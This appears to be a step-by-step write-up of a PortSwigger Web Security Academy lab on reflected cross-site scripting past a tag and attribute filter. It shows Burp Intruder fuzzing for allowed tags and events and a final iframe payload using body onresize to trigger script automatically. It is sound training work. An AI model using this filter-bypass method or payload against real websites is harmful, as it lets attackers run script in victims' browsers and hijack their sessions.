## Lab 14 : Reflected XSS into HTML context with most tags and attributes blocked

Searched this `<img src=1 onerror=print()>` and got **"Tag is not allowed"** , means our request is getting blocked if we send xss payload.

```http
GET /?search=<img+src%3D1+onerror%3Dprint()> HTTP/2
Host: 0a3c00df042246dc809d3fff0096001b.web-security-academy.net
Cookie: session=QRmgNOuu35mvV8Llg3io9YuZTBHA8pUn
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a3c00df042246dc809d3fff0096001b.web-security-academy.net/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
```

So now i sent same request to Intruder and changed the search parameter to `<>` .And Added `§` between `<>` .

```http
GET /?search=<§§> HTTP/2
Host: 0a3c00df042246dc809d3fff0096001b.web-security-academy.net
Cookie: session=QRmgNOuu35mvV8Llg3io9YuZTBHA8pUn
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a3c00df042246dc809d3fff0096001b.web-security-academy.net/?search=hello123
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```
Then from XSS cheat sheet [XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) , I copied `Copy tags to clipboard` and pasted in `Payload configuration` by clicking `Paste` in Intruder . Then `Start Attack` .



From the above image for `body` payload I got 200 response. 



From the above image I searched for `<body%20=1>` and then found how it's actually getting stored.
---

So as we know the `body` parameter causing 200 response, it's correct and ready to exploit. 

- Now lets set a new payload in search parameter
```html
<body%20=1>
```
The `%20` is encoding of space(` `). 

Now set the `§` like this, and again to XSS cheat sheet and copy the `Copy events to clipboard` . And click `Paste` in Intruder payload configuration , and start attack.
```http
GET /?search=<body%20§§=1> HTTP/2
```

By the below image I got many 200 responses which will work. But I choose `onresize=`, as out of the other events only this can occur payload automatically without victim intervention .


I'll use this `"><body onresize=print()>` payload , as when the site loads it automatically triggers.

Now open `Go to exploit server` in the lab ,in `Body` part I used this code
```text
<iframe src="https://your-lab-id.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

We have to URL encode the payload or else it may not work.

